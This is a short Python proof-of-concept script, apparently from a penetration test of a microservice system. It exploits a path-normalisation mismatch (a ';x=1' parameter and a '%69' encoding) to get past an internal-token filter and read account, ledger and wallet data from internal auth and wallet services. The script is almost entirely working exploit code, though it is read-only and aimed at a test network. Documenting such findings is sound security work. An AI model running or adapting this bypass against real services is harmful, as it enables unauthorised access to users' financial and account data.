"""PoC08 — InternalTokenFilter bypass from INSIDE the Docker network (simulates a compromised internal container).
Run inside the fraud-detection-service container (python, no extra tools). GET only (read-only endpoints).
The filter skips requests whose raw request URI does not start with "/internal/", while Spring MVC decodes
"%69" and drops ";params" before matching the handler.
"""
import sys, urllib.request, urllib.error
acc = sys.argv[1]
targets = [
    ("auth", "http://auth-service:8080/internal/accounts/" + acc),
    ("auth", "http://auth-service:8080/internal;x=1/accounts/" + acc),
    ("auth", "http://auth-service:8080/%69nternal/accounts/" + acc),
    ("wallet", "http://wallet-ledger-service:8080/internal/ledger/integrity"),
    ("wallet", "http://wallet-ledger-service:8080/internal;x=1/ledger/integrity"),
    ("wallet", "http://wallet-ledger-service:8080/%69nternal/wallets/by-account/" + acc),
]
for svc, url in targets:
    try:
        with urllib.request.urlopen(url, timeout=10) as r:
            body = r.read().decode()[:160]
            print(svc, r.status, url.split(":8080")[1], "|", body)
    except urllib.error.HTTPError as e:
        print(svc, e.code, url.split(":8080")[1], "|", e.read().decode()[:120])
